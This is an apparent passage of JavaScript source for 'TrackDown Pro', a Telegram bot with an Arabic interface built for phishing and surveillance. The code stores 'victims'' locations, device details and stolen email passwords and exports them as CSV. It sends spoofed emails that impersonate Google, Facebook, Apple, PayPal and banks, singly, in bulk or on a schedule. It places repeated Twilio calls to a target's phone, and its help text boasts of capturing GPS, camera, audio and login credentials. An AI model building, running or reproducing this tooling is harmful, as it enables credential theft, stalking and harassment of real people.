        bot.sendMessage(chatId, "⚠️ <b>خدمة Twilio غير مفعّلة!</b>", {parse_mode: "HTML"});
        return;
    }
    bot.sendMessage(chatId, "📩 <b>SMS جماعي</b>\n\nأرسل الأرقام (كل رقم بسطر) ثم النص:\n\nمثال:\n<code>+966501234567\n+966509876543\nمرحباً هذه رسالة تجريبية</code>", {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
} else if(callbackQuery.data=="export_csv"){
    try {
        const victimsRes = await pool.query(`SELECT ip, country, city, device, browser, template, is_vpn, latitude, longitude, created_at FROM victims WHERE user_id = $1 ORDER BY created_at DESC LIMIT 100`, [chatId.toString(36)]);
        const credsRes = await pool.query(`SELECT platform, email, password, phone, created_at FROM credentials WHERE user_id = $1 ORDER BY created_at DESC LIMIT 100`, [chatId.toString(36)]);
        
        if(victimsRes.rows.length === 0 && credsRes.rows.length === 0) {
            bot.sendMessage(chatId, "📤 لا توجد بيانات للتصدير!", {parse_mode: "HTML"});
            return;
        }
        
        let csvContent = "=== VICTIMS ===\nIP,Country,City,Device,Browser,Template,VPN,Lat,Lon,Date\n";
        victimsRes.rows.forEach(v => {
            csvContent += `${v.ip},${v.country},${v.city},${v.device || ''},${v.browser || ''},${v.template},${v.is_vpn},${v.latitude || ''},${v.longitude || ''},${v.created_at}\n`;
        });
        
        csvContent += "\n=== CREDENTIALS ===\nPlatform,Email,Password,Phone,Date\n";
        credsRes.rows.forEach(c => {
            csvContent += `${c.platform},${c.email},${c.password},${c.phone || ''},${c.created_at}\n`;
        });
        
        const buffer = Buffer.from(csvContent, 'utf-8');
        bot.sendDocument(chatId, buffer, {caption: "📤 بياناتك المصدّرة"}, {filename: 'trackdown_export.csv', contentType: 'text/csv'});
    } catch(e) {
        bot.sendMessage(chatId, "❌ خطأ في التصدير: " + e.message, {parse_mode: "HTML"});
    }
} else if(callbackQuery.data=="block_ip"){
    bot.sendMessage(chatId, "🚫 <b>حظر IP</b>\n\nأرسل عنوان IP لحظره:\n\nمثال: <code>192.168.1.1</code>", {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
} else if(callbackQuery.data=="set_discord"){
    bot.sendMessage(chatId, "🔔 <b>إعداد Discord Webhook</b>\n\nأرسل رابط Webhook الخاص بقناة Discord لتلقي الإشعارات:\n\nمثال: <code>https://discord.com/api/webhooks/...</code>", {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
} else if(callbackQuery.data=="set_vip"){
    bot.sendMessage(chatId, "⭐ <b>دول VIP</b>\n\nأرسل أسماء الدول للتنبيه الخاص (مفصولة بفاصلة):\n\nمثال: <code>Saudi Arabia,United Arab Emirates,Kuwait</code>", {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
} else if(callbackQuery.data=="spamcalls"){
    if(!twilioClient) {
        bot.sendMessage(chatId, "⚠️ <b>خدمة Twilio غير مفعّلة!</b>\n\nيرجى إضافة بيانات Twilio في الإعدادات:\n• TWILIO_SID\n• TWILIO_TOKEN\n• TWILIO_NUMBER", {parse_mode: "HTML"});
        return;
    }
    bot.sendMessage(chatId, "📞 <b>أداة المكالمات الحقيقية</b>\n\n⚠️ <b>تحذير:</b> هذه مكالمات حقيقية عبر Twilio!\n\nأدخل رقم الهدف مع رمز الدولة:\n(مثال: +966501234567)", {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
} else if(callbackQuery.data=="callmenu"){
    bot.sendMessage(chatId, "📞 <b>اختر نوع المكالمة:</b>", {
        parse_mode: "HTML",
        reply_markup: JSON.stringify({
            "inline_keyboard": [
                [{text: "🔔 مكالمة واحدة", callback_data: "call_single"}],
                [{text: "📢 5 مكالمات متتالية", callback_data: "call_spam5"}],
                [{text: "🔙 رجوع", callback_data: "back_main"}]
            ]
        })
    });
} else if(callbackQuery.data=="bulk_email"){
    emailState.set(chatId, {step: "bulk_company"});
    const companyButtons = {
        inline_keyboard: [
            [{text: "🔍 Google", callback_data: "bulk_google"}, {text: "📘 Facebook", callback_data: "bulk_facebook"}],
            [{text: "📷 Instagram", callback_data: "bulk_instagram"}, {text: "💬 WhatsApp", callback_data: "bulk_whatsapp"}],
            [{text: "🍎 Apple", callback_data: "bulk_apple"}, {text: "🪟 Microsoft", callback_data: "bulk_microsoft"}],
            [{text: "🔙 رجوع", callback_data: "fake_email"}]
        ]
    };
    bot.sendMessage(chatId, `📧 <b>بريد جماعي</b>\n\nاختر الشركة:`, {parse_mode: "HTML", reply_markup: JSON.stringify(companyButtons)});
} else if(callbackQuery.data.startsWith("bulk_") && callbackQuery.data !== "bulk_email"){
    const company = callbackQuery.data.replace("bulk_", "");
    emailState.set(chatId, {step: "bulk_emails", company: company});
    bot.sendMessage(chatId, `📧 <b>بريد جماعي - ${emailTemplates[company]?.name || company}</b>\n\nأرسل قائمة البريد الإلكتروني (كل بريد بسطر):\n\n<code>email1@example.com\nemail2@example.com\nemail3@example.com</code>`, {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
} else if(callbackQuery.data=="schedule_email"){
    emailState.set(chatId, {step: "schedule_company"});
    const companyButtons = {
        inline_keyboard: [
            [{text: "🔍 Google", callback_data: "sched_google"}, {text: "📘 Facebook", callback_data: "sched_facebook"}],
            [{text: "📷 Instagram", callback_data: "sched_instagram"}, {text: "💬 WhatsApp", callback_data: "sched_whatsapp"}],
            [{text: "🔙 رجوع", callback_data: "fake_email"}]
        ]
    };
    bot.sendMessage(chatId, `⏰ <b>جدولة بريد</b>\n\nاختر الشركة:`, {parse_mode: "HTML", reply_markup: JSON.stringify(companyButtons)});
} else if(callbackQuery.data.startsWith("sched_")){
    const company = callbackQuery.data.replace("sched_", "");
    emailState.set(chatId, {step: "schedule_email_target", company: company});
    bot.sendMessage(chatId, `⏰ <b>جدولة بريد - ${emailTemplates[company]?.name || company}</b>\n\nأرسل البريد الإلكتروني للضحية:`, {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
} else if(callbackQuery.data=="qr_code"){
    bot.sendMessage(chatId, `📱 <b>QR Code Generator</b>\n\nأرسل الرابط لتحويله لـ QR Code:`, {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
    waitingQRCode.add(chatId);
} else if(callbackQuery.data=="vpn_settings"){
    const vpnButtons = {
        inline_keyboard: [
            [{text: "🔴 حظر VPN تلقائي", callback_data: "block_vpn_auto"}],
            [{text: "🟢 السماح بـ VPN", callback_data: "allow_vpn"}],
            [{text: "🌍 قائمة بيضاء للدول", callback_data: "whitelist_countries"}],
            [{text: "🔙 رجوع", callback_data: "back_main"}]
        ]
    };
    bot.sendMessage(chatId, `🛡️ <b>إعدادات VPN والحماية</b>\n\nاختر الإعداد:`, {parse_mode: "HTML", reply_markup: JSON.stringify(vpnButtons)});
} else if(callbackQuery.data=="block_vpn_auto"){
    userSettings.set(chatId, {...(userSettings.get(chatId) || {}), blockVPN: true});
    bot.sendMessage(chatId, `✅ <b>تم تفعيل حظر VPN التلقائي!</b>\n\nالزوار الذين يستخدمون VPN سيتم حظرهم تلقائياً.`, {parse_mode: "HTML"});
} else if(callbackQuery.data=="allow_vpn"){
    userSettings.set(chatId, {...(userSettings.get(chatId) || {}), blockVPN: false});
    bot.sendMessage(chatId, `✅ <b>تم السماح بـ VPN!</b>\n\nالزوار يمكنهم الوصول حتى لو كانوا يستخدمون VPN.`, {parse_mode: "HTML"});
} else if(callbackQuery.data=="whitelist_countries"){
    bot.sendMessage(chatId, `🌍 <b>قائمة بيضاء للدول</b>\n\nأرسل أسماء الدول المسموح بها فقط (مفصولة بفاصلة):\n\n<code>Saudi Arabia,Egypt,Jordan</code>\n\nأو أرسل <code>all</code> للسماح بجميع الدول.`, {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
    waitingWhitelist.add(chatId);
} else if(callbackQuery.data=="advanced_stats"){
    try {
        const todayVictims = await pool.query(`SELECT COUNT(*) as cnt FROM victims WHERE user_id = $1 AND DATE(created_at) = CURRENT_DATE`, [chatId.toString(36)]);
        const weekVictims = await pool.query(`SELECT COUNT(*) as cnt FROM victims WHERE user_id = $1 AND created_at > NOW() - INTERVAL '7 days'`, [chatId.toString(36)]);
        const monthVictims = await pool.query(`SELECT COUNT(*) as cnt FROM victims WHERE user_id = $1 AND created_at > NOW() - INTERVAL '30 days'`, [chatId.toString(36)]);
        const topBrowsers = await pool.query(`SELECT browser, COUNT(*) as cnt FROM victims WHERE user_id = $1 GROUP BY browser ORDER BY cnt DESC LIMIT 5`, [chatId.toString(36)]);
        const topDevices = await pool.query(`SELECT device, COUNT(*) as cnt FROM victims WHERE user_id = $1 GROUP BY device ORDER BY cnt DESC LIMIT 5`, [chatId.toString(36)]);
        
        let msg = `📊 <b>إحصائيات متقدمة:</b>\n\n`;
        msg += `📅 <b>اليوم:</b> ${todayVictims.rows[0]?.cnt || 0} ضحية\n`;
        msg += `📅 <b>هذا الأسبوع:</b> ${weekVictims.rows[0]?.cnt || 0} ضحية\n`;
        msg += `📅 <b>هذا الشهر:</b> ${monthVictims.rows[0]?.cnt || 0} ضحية\n\n`;
        
        if(topBrowsers.rows.length > 0) {
            msg += `🌐 <b>أكثر المتصفحات:</b>\n`;
            topBrowsers.rows.forEach((r, i) => msg += `${i+1}. ${r.browser || 'غير معروف'}: ${r.cnt}\n`);
            msg += `\n`;
        }
        
        if(topDevices.rows.length > 0) {
            msg += `📱 <b>أكثر الأجهزة:</b>\n`;
            topDevices.rows.forEach((r, i) => msg += `${i+1}. ${r.device || 'غير معروف'}: ${r.cnt}\n`);
        }
        
        bot.sendMessage(chatId, msg, {parse_mode: "HTML"});
    } catch(e) {
        bot.sendMessage(chatId, "📊 لا توجد بيانات كافية بعد.", {parse_mode: "HTML"});
    }
} else if(callbackQuery.data=="daily_report"){
    const settings = userSettings.get(chatId) || {};
    settings.dailyReport = !settings.dailyReport;
    userSettings.set(chatId, settings);
    bot.sendMessage(chatId, `📋 <b>التقارير اليومية:</b> ${settings.dailyReport ? '✅ مفعّلة' : '❌ معطّلة'}\n\n${settings.dailyReport ? 'ستصلك إحصائيات يومية كل 24 ساعة.' : 'لن تصلك تقارير تلقائية.'}`, {parse_mode: "HTML"});
} else if(callbackQuery.data=="screen_record"){
    bot.sendMessage(chatId, `📹 <b>تسجيل الشاشة</b>\n\n⚠️ هذه الميزة تتطلب موافقة المستخدم عبر المتصفح.\n\nعند إنشاء رابط جديد، سيُطلب من الضحية السماح بمشاركة الشاشة.\n\n✅ الميزة مفعّلة تلقائياً في جميع القوالب.`, {parse_mode: "HTML"});
} else if(callbackQuery.data=="live_gps"){
    const settings = userSettings.get(chatId) || {};
    settings.liveGPS = !settings.liveGPS;
    userSettings.set(chatId, settings);
    bot.sendMessage(chatId, `📍 <b>تتبع GPS المستمر:</b> ${settings.liveGPS ? '✅ مفعّل' : '❌ معطّل'}\n\n${settings.liveGPS ? 'سيتم إرسال موقع الضحية كل 60 ثانية.' : 'سيتم إرسال الموقع مرة واحدة فقط.'}`, {parse_mode: "HTML"});
}
});

// Store pending call targets
const pendingCalls = new Map();

bot.on('message', async (msg) => {
    // Handle real Twilio calls
    if(msg?.reply_to_message?.text?.includes("أداة المكالمات الحقيقية") || msg?.reply_to_message?.text?.includes("أدخل رقم الهدف")){
        const chatId = msg.chat.id;
        const targetNumber = msg.text.trim();
        
        if(!targetNumber.startsWith('+')) {
            bot.sendMessage(chatId, "⚠️ يجب أن يبدأ الرقم بـ + ورمز الدولة\nمثال: +966501234567", {parse_mode: "HTML"});
            return;
        }
        
        pendingCalls.set(chatId, targetNumber);
        
        bot.sendMessage(chatId, `📞 <b>رقم الهدف:</b> <code>${targetNumber}</code>\n\n<b>اختر عدد المكالمات:</b>`, {
            parse_mode: "HTML",
            reply_markup: JSON.stringify({
                "inline_keyboard": [
                    [{text: "📞 مكالمة واحدة", callback_data: "call_1"}],
                    [{text: "📞📞 3 مكالمات", callback_data: "call_3"}],
                    [{text: "📞📞📞 5 مكالمات", callback_data: "call_5"}],
                    [{text: "🔥 10 مكالمات", callback_data: "call_10"}]
                ]
            })
        });
    }
});

// Make real Twilio call
async function makeCall(to, chatId) {
    if(!twilioClient || !process.env.TWILIO_NUMBER) {
        return { success: false, error: "Twilio not configured" };
    }
    
    try {
        const call = await twilioClient.calls.create({
            twiml: '<Response><Say language="ar-SA">مرحباً، هذه مكالمة تجريبية من نظام TrackDown. شكراً لك.</Say><Pause length="2"/><Say language="en-US">Hello, this is a test call from TrackDown system. Thank you.</Say></Response>',
            to: to,
            from: process.env.TWILIO_NUMBER
        });
        return { success: true, sid: call.sid };
    } catch(error) {
        return { success: false, error: error.message };
    }
}

// Handle call callbacks
bot.on('callback_query', async (query) => {
    if(query.data.startsWith('call_')) {
        const chatId = query.message.chat.id;
        const count = parseInt(query.data.split('_')[1]);
        const targetNumber = pendingCalls.get(chatId);
        
        if(!targetNumber) {
            bot.answerCallbackQuery(query.id, {text: "انتهت الجلسة، أعد المحاولة"});
            return;
        }
        
        bot.answerCallbackQuery(query.id);
        bot.sendMessage(chatId, `🚀 <b>جاري إجراء ${count} مكالمة...</b>\n\n📞 الهدف: <code>${targetNumber}</code>`, {parse_mode: "HTML"});
        
        let success = 0, failed = 0;
        
        for(let i = 0; i < count; i++) {
            const result = await makeCall(targetNumber, chatId);
            if(result.success) {
                success++;
                bot.sendMessage(chatId, `✅ المكالمة ${i+1}: تم الإرسال\nSID: <code>${result.sid}</code>`, {parse_mode: "HTML"});
            } else {
                failed++;
                let errorMsg = result.error;
                if(result.error.includes('unverified') || result.error.includes('Trial')) {
                    errorMsg = "حساب Twilio تجريبي! يجب ترقية الحساب أو إضافة الرقم كـ Verified في لوحة تحكم Twilio";
                }
                bot.sendMessage(chatId, `❌ المكالمة ${i+1}: فشل\n⚠️ ${errorMsg}`, {parse_mode: "HTML"});
                if(result.error.includes('Trial')) break; // Stop if trial limitation
            }
            
            // Wait 2 seconds between calls
            if(i < count - 1) await new Promise(r => setTimeout(r, 2000));
        }
        
        bot.sendMessage(chatId, `\n📊 <b>النتيجة النهائية:</b>\n✅ نجح: ${success}\n❌ فشل: ${failed}`, {parse_mode: "HTML"});
        pendingCalls.delete(chatId);
    }
});

function sendHelp(chatId) {
  bot.sendMessage(chatId, `📖 <b>دليل استخدام TrackDown Pro:</b>\n\n<b>1️⃣ الخطوة الأولى:</b>\nاضغط "إنشاء رابط جديد" أو أرسل /create\n\n<b>2️⃣ الخطوة الثانية:</b>\nأدخل رابط التحويل (مثل: https://google.com)\n\n<b>3️⃣ الخطوة الثالثة:</b>\nستحصل على 4 روابط مختلفة:\n\n🛡️ <b>Cloudflare:</b>\nصفحة فحص أمان وهمية - الأقوى لجمع كل البيانات\n\n🔐 <b>Login:</b>\nصفحة تسجيل دخول - لالتقاط كلمات المرور\n\n🎁 <b>Prize:</b>\nصفحة جائزة - لجمع الأسماء والهواتف\n\n🖼️ <b>WebView:</b>\nإطار مخفي - لمواقع محددة\n\n<b>📊 ماذا ستحصل؟</b>\n• موقع GPS دقيق\n• صور من الكاميرا\n• تسجيل صوتي\n• بصمة الجهاز الكاملة\n• بيانات تسجيل الدخول (إن أدخلها)\n\n⚠️ <i>ملاحظة: بعض المواقع تمنع الإطارات (WebView). استخدم Cloudflare للأفضل.</i>`, {parse_mode: "HTML"});
}

let users = new Set();
const userFakeMsg = new Map();
const waitingFakeCustom = new Set();
bot.on('message', async (msg) => { 
    users.add(msg.chat.id);
    const chatId = msg.chat.id;
    
    // Handle fake custom message
    if(waitingFakeCustom.has(chatId) && msg.text && !msg.text.startsWith('/')) {
        waitingFakeCustom.delete(chatId);
        userFakeMsg.set(chatId, {type: "custom", title: "تنبيه", msg: msg.text});
        bot.sendMessage(chatId, `✅ تم حفظ رسالتك المخصصة:\n\n<i>"${msg.text}"</i>\n\nستظهر للضحية عند فتح الرابط التالي.`, {parse_mode: "HTML"});
        return;
    }
    
    // Handle QR Code generation
    if(waitingQRCode.has(chatId) && msg.text && !msg.text.startsWith('/')) {
        waitingQRCode.delete(chatId);
        const qrUrl = `${hostURL}/qr/${encodeURIComponent(msg.text)}`;
        bot.sendPhoto(chatId, `https://api.qrserver.com/v1/create-qr-code/?size=300x300&data=${encodeURIComponent(msg.text)}`, {
            caption: `📱 <b>QR Code جاهز!</b>\n\n🔗 الرابط: <code>${msg.text}</code>\n\n💡 امسح الكود بكاميرا الهاتف لفتح الرابط`,
            parse_mode: "HTML"
        });
        return;
    }
    
    // Handle whitelist countries
    if(waitingWhitelist.has(chatId) && msg.text && !msg.text.startsWith('/')) {
        waitingWhitelist.delete(chatId);
        const settings = userSettings.get(chatId) || {};
        if(msg.text.toLowerCase() === 'all') {
            settings.whitelist = null;
            bot.sendMessage(chatId, `✅ <b>تم السماح بجميع الدول!</b>`, {parse_mode: "HTML"});
        } else {
            settings.whitelist = msg.text.split(',').map(c => c.trim());
            bot.sendMessage(chatId, `✅ <b>تم تعيين القائمة البيضاء:</b>\n\n${settings.whitelist.join(', ')}\n\n<i>فقط الزوار من هذه الدول يمكنهم الوصول.</i>`, {parse_mode: "HTML"});
        }
        userSettings.set(chatId, settings);
        return;
    }
    
    // Handle bulk email
    const bulkState = emailState.get(chatId);
    if(bulkState && bulkState.step === "bulk_emails" && msg.text && !msg.text.startsWith('/')) {
        const emails = msg.text.split('\n').map(e => e.trim()).filter(e => e.includes('@'));
        if(emails.length === 0) {
            bot.sendMessage(chatId, "❌ لم يتم العثور على عناوين بريد صالحة!", {parse_mode: "HTML"});
            emailState.delete(chatId);
            return;
        }
        bulkState.emails = emails;
        bulkState.step = "bulk_link";
        emailState.set(chatId, bulkState);
        bot.sendMessage(chatId, `📧 <b>تم العثور على ${emails.length} بريد</b>\n\nأرسل رابط التتبع:`, {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
        return;
    }
    
    if(bulkState && bulkState.step === "bulk_link" && msg.text && !msg.text.startsWith('/')) {
        bulkState.trackingLink = msg.text.trim();
        bulkState.step = "bulk_body";
        emailState.set(chatId, bulkState);
        bot.sendMessage(chatId, `🔗 <b>تم حفظ الرابط</b>\n\nأرسل محتوى الرسالة:`, {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
        return;
    }
    
    if(bulkState && bulkState.step === "bulk_body" && msg.text && !msg.text.startsWith('/')) {
        const template = emailTemplates[bulkState.company];
        if(!template || !process.env.SMTP_HOST) {
            emailState.delete(chatId);
            bot.sendMessage(chatId, "❌ خطأ في الإعدادات!", {parse_mode: "HTML"});
            return;
        }
        
        bot.sendMessage(chatId, `⏳ <b>جاري إرسال ${bulkState.emails.length} بريد...</b>`, {parse_mode: "HTML"});
        
        const transporter = nodemailer.createTransport({
            host: process.env.SMTP_HOST,
            port: parseInt(process.env.SMTP_PORT) || 587,
            secure: false,
            auth: { user: process.env.SMTP_USER, pass: process.env.SMTP_PASS }
        });
        
        let sent = 0, failed = 0;
        for(const email of bulkState.emails) {
            try {
                const emailHtml = template.template(bulkState.trackingLink, msg.text.replace(/\n/g, '<br>'), 'cid:logo');
                const logoFiles = { google: 'google.svg', facebook: 'facebook.svg', instagram: 'instagram.svg', whatsapp: 'whatsapp.svg', apple: 'apple.svg', microsoft: 'microsoft.svg', amazon: 'amazon.svg', paypal: 'paypal.svg', netflix: 'netflix.svg', uber: 'uber.svg', spotify: 'spotify.svg', discord: 'discord.svg', binance: 'binance.svg', telegram_app: 'telegram.svg', bank: null };
                const mailOptions = {
                    from: `"${template.name}" <${process.env.SMTP_USER}>`,
                    replyTo: template.from,
                    to: email,
                    subject: template.subject,
                    html: emailHtml
                };
                if(logoFiles[bulkState.company]) {
                    const logoPath = `public/logos/${logoFiles[bulkState.company]}`;
                    if(fs.existsSync(logoPath)) {
                        mailOptions.attachments = [{ filename: logoFiles[bulkState.company], path: logoPath, cid: 'logo' }];
                    }
                }
                await transporter.sendMail(mailOptions);
                sent++;
            } catch(e) { failed++; }
        }
        
        emailState.delete(chatId);
        bot.sendMessage(chatId, `✅ <b>تم الإرسال الجماعي!</b>\n\n📧 نجح: ${sent}\n❌ فشل: ${failed}`, {parse_mode: "HTML"});
        return;
    }
    
    // Handle scheduled email
    if(bulkState && bulkState.step === "schedule_email_target" && msg.text && !msg.text.startsWith('/')) {
        bulkState.targetEmail = msg.text.trim();
        bulkState.step = "schedule_time";
        emailState.set(chatId, bulkState);
        bot.sendMessage(chatId, `⏰ <b>أرسل وقت الإرسال:</b>\n\nبالتنسيق: <code>HH:MM</code>\n\nمثال: <code>14:30</code> للإرسال الساعة 2:30 مساءً`, {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
        return;
    }
    
    if(bulkState && bulkState.step === "schedule_time" && msg.text && !msg.text.startsWith('/')) {
        const [hours, minutes] = msg.text.split(':').map(Number);
        if(isNaN(hours) || isNaN(minutes)) {
            bot.sendMessage(chatId, "❌ تنسيق غير صحيح! استخدم HH:MM", {parse_mode: "HTML"});
            return;
        }
        bulkState.scheduleTime = { hours, minutes };
        bulkState.step = "schedule_link";
        emailState.set(chatId, bulkState);
        bot.sendMessage(chatId, `🔗 <b>أرسل رابط التتبع:</b>`, {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
        return;
    }
    
    if(bulkState && bulkState.step === "schedule_link" && msg.text && !msg.text.startsWith('/')) {
        bulkState.trackingLink = msg.text.trim();
        bulkState.step = "schedule_body";
        emailState.set(chatId, bulkState);
        bot.sendMessage(chatId, `📝 <b>أرسل محتوى الرسالة:</b>`, {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
        return;
    }
    
    if(bulkState && bulkState.step === "schedule_body" && msg.text && !msg.text.startsWith('/')) {
        const template = emailTemplates[bulkState.company];
        const { hours, minutes } = bulkState.scheduleTime;
        
        const job = schedule.scheduleJob({ hour: hours, minute: minutes }, async () => {
            try {
                const transporter = nodemailer.createTransport({
                    host: process.env.SMTP_HOST,
                    port: parseInt(process.env.SMTP_PORT) || 587,
                    secure: false,
                    auth: { user: process.env.SMTP_USER, pass: process.env.SMTP_PASS }
                });
                
                const emailHtml = template.template(bulkState.trackingLink, msg.text.replace(/\n/g, '<br>'), 'cid:logo');
                await transporter.sendMail({
                    from: `"${template.name}" <${process.env.SMTP_USER}>`,
                    to: bulkState.targetEmail,
                    subject: template.subject,
                    html: emailHtml
                });
                
                bot.sendMessage(chatId, `✅ <b>تم إرسال البريد المجدول!</b>\n\n📧 إلى: ${bulkState.targetEmail}`, {parse_mode: "HTML"});
            } catch(e) {
                bot.sendMessage(chatId, `❌ فشل إرسال البريد المجدول: ${e.message}`, {parse_mode: "HTML"});
            }
        });
        
        emailState.delete(chatId);
        bot.sendMessage(chatId, `✅ <b>تم جدولة البريد!</b>\n\n📧 إلى: <code>${bulkState.targetEmail}</code>\n⏰ الوقت: ${hours}:${minutes.toString().padStart(2, '0')}\n🏢 الشركة: ${template.name}\n\n<i>سيتم الإرسال تلقائياً في الوقت المحدد.</i>`, {parse_mode: "HTML"});
        return;
    }
    
    // Handle email state
    const state = emailState.get(chatId);
    if(state && msg.text && !msg.text.startsWith('/')) {
        if(state.step === "custom_name") {
            state.customName = msg.text;
            state.step = "custom_from";
            emailState.set(chatId, state);
            bot.sendMessage(chatId, "📧 أرسل عنوان البريد المزيف للمرسل:\n\n<i>مثال: security@company.com</i>", {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
        } else if(state.step === "custom_from") {
            state.customFrom = msg.text;
            state.step = "custom_subject";
            emailState.set(chatId, state);
            bot.sendMessage(chatId, "📝 أرسل عنوان الرسالة (Subject):", {reply_markup: JSON.stringify({"force_reply": true})});
        } else if(state.step === "custom_subject") {
            state.customSubject = msg.text;
            state.step = "target_email";
            emailState.set(chatId, state);
            bot.sendMessage(chatId, "📧 أرسل البريد الإلكتروني للضحية:", {reply_markup: JSON.stringify({"force_reply": true})});
        } else if(state.step === "target_email") {
            state.targetEmail = msg.text;
            state.step = "tracking_link";
            emailState.set(chatId, state);
            bot.sendMessage(chatId, "🔗 <b>أرسل رابط التتبع الخاص بك:</b>\n\n<i>هذا الرابط سيظهر كزر في الرسالة، عند ضغط الضحية عليه سيفتح صفحة التتبع</i>\n\n💡 أنشئ رابط أولاً من القائمة الرئيسية إذا لم يكن لديك واحد", {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
        } else if(state.step === "tracking_link") {
            state.trackingLink = msg.text.trim();
            state.step = "email_body";
            emailState.set(chatId, state);
            bot.sendMessage(chatId, "📝 أرسل محتوى الرسالة (النص الذي سيظهر قبل الزر):", {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
        } else if(state.step === "email_body") {
            const body = msg.text;
            const trackingLink = state.trackingLink || "#";
            let template = state.template ? emailTemplates[state.template] : null;
            
            // Check if SMTP is configured
            if(!process.env.SMTP_HOST || !process.env.SMTP_USER || !process.env.SMTP_PASS) {
                emailState.delete(chatId);
                bot.sendMessage(chatId, `❌ <b>لم يتم إعداد SMTP!</b>\n\nلإرسال البريد، تحتاج إضافة:\n\n<code>SMTP_HOST</code> - خادم SMTP\n<code>SMTP_PORT</code> - المنفذ (587)\n<code>SMTP_USER</code> - اسم المستخدم\n<code>SMTP_PASS</code> - كلمة المرور\n\n💡 يمكنك استخدام Gmail, Outlook, SendGrid, أو أي خدمة SMTP أخرى.`, {parse_mode: "HTML"});
                return;
            }
            
            let emailHtml;
            let fromName, fromEmail, subject;
            
            if(template && template.template) {
                // Use professional HTML template with CID embedded logos
                emailHtml = template.template(trackingLink, body.replace(/\n/g, '<br>'), 'cid:logo');
                fromName = template.name;
                fromEmail = template.from;
                subject = template.subject;
            } else {
                // Custom template
                fromName = state.customName;
                fromEmail = state.customFrom;
                subject = state.customSubject;
                emailHtml = `
                    <div style="font-family: Arial, sans-serif; max-width: 600px; margin: 0 auto; background: #fff; border: 1px solid #ddd; border-radius: 8px;">
                        <div style="background: #333; padding: 20px; text-align: center; border-radius: 8px 8px 0 0;">
                            <h2 style="color: #fff; margin: 0;">${fromName}</h2>
                        </div>
                        <div style="padding: 30px;">
                            <p style="font-size: 15px; line-height: 1.6; color: #333;">${body.replace(/\n/g, '<br>')}</p>
                            <div style="text-align: center; margin: 30px 0;">
                                <a href="${trackingLink}" style="display: inline-block; background: #007bff; color: #fff; padding: 12px 32px; border-radius: 6px; text-decoration: none; font-weight: bold;">اضغط هنا</a>
                            </div>
                        </div>
                        <div style="background: #f5f5f5; padding: 16px; text-align: center; border-radius: 0 0 8px 8px;">
                            <p style="font-size: 12px; color: #666; margin: 0;">هذه رسالة آلية</p>
                        </div>
                    </div>`;
            }
            
            try {
                const transporter = nodemailer.createTransport({
                    host: process.env.SMTP_HOST,
                    port: parseInt(process.env.SMTP_PORT) || 587,
                    secure: false,
                    auth: {
                        user: process.env.SMTP_USER,
                        pass: process.env.SMTP_PASS
                    }
                });
                
                // Get logo file for selected company
                const logoFiles = {
                    google: 'google.svg',
                    facebook: 'facebook.svg',
                    instagram: 'instagram.svg',
                    whatsapp: 'whatsapp.svg',
                    apple: 'apple.svg',
                    microsoft: 'microsoft.svg',
                    amazon: 'amazon.svg',
                    paypal: 'paypal.svg',
                    netflix: 'netflix.svg',
                    uber: 'uber.svg',
                    spotify: 'spotify.svg',
                    discord: 'discord.svg',
                    binance: 'binance.svg',
                    telegram_app: 'telegram.svg',
                    bank: null
                };
                
                const mailOptions = {
                    from: `"${fromName}" <${process.env.SMTP_USER}>`,
                    replyTo: fromEmail,
                    to: state.targetEmail,
                    subject: subject,
                    html: emailHtml
                };
                
                // Add embedded logo if available
                if(state.company && logoFiles[state.company]) {
                    const logoPath = `public/logos/${logoFiles[state.company]}`;
                    if(fs.existsSync(logoPath)) {
                        mailOptions.attachments = [{
                            filename: logoFiles[state.company],
                            path: logoPath,
                            cid: 'logo'
                        }];
                    }
                }
                
                await transporter.sendMail(mailOptions);
                
                emailState.delete(chatId);
                bot.sendMessage(chatId, `✅ <b>تم إرسال البريد بنجاح!</b>\n\n📧 إلى: <code>${state.targetEmail}</code>\n🏢 باسم: <b>${fromName}</b>\n📝 العنوان: ${subject}\n🔗 الرابط: <code>${trackingLink}</code>\n\n💡 عندما يضغط الضحية على الزر في الرسالة، سيفتح رابط التتبع الخاص بك!`, {parse_mode: "HTML"});
            } catch(err) {
                emailState.delete(chatId);
                bot.sendMessage(chatId, `❌ <b>فشل إرسال البريد!</b>\n\n<code>${err.message}</code>`, {parse_mode: "HTML"});
            }
        }
        return;
    }
});

function sendStats(chatId) {
    bot.sendMessage(chatId, `📊 <b>Bot Statistics:</b>\n\n👥 Total Users: <code>${users.size}</code>\n🚀 Uptime: <code>${Math.floor(process.uptime() / 60)} minutes</code>`, {parse_mode: "HTML"});
}

async function broadcast(chatId, text) {
    let success = 0;
    for (let user of users) {
        try {
            await bot.sendMessage(user, `📢 <b>Broadcast Message:</b>\n\n${text}`, {parse_mode: "HTML"});
            success++;
        } catch(e){}
    }
    bot.sendMessage(chatId, `✅ Broadcast sent to ${success}/${users.size} users.`, {parse_mode: "HTML"});
}
bot.on('polling_error', (error) => {
//console.log(error.code); 
});

// Discord Webhook sender
async function sendToDiscord(webhookUrl, message, imageBuffer = null) {
    try {
        if(imageBuffer) {
            const FormData = require('form-data');
            const form = new FormData();
            form.append('content', message);
            form.append('file', imageBuffer, 'capture.png');
            await fetch(webhookUrl, { method: 'POST', body: form });
        } else {
            await fetch(webhookUrl, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ content: message })
            });
        }
    } catch(e) {}
}

// User settings cache (defined at top)

async function getUserSettings(userId) {
    if(userSettings.has(userId)) return userSettings.get(userId);
    try {
